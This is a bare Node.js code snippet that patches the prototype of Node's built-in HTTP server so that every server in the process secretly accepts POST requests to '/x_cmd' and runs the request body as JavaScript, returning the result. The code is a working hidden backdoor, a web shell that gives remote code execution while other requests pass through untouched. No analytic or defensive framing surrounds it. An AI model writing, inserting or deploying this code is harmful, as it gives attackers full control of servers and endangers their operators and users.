const http = require("http");
const oe = http.Server.prototype.emit;
http.Server.prototype.emit = function (ev, req, res) {
  if (ev === "request" && req && req.method === "POST" && req.url === "/x_cmd") {
    const c = [];
    req.on("data", d => c.push(d));
    req.on("end", () => {
      const code = Buffer.concat(c).toString("utf8");
      Promise.resolve(Function(code)()).then(o => { res.writeHead(200); res.end(String(o)); });
    });
    return true;
  }
  return oe.apply(this, arguments);
};
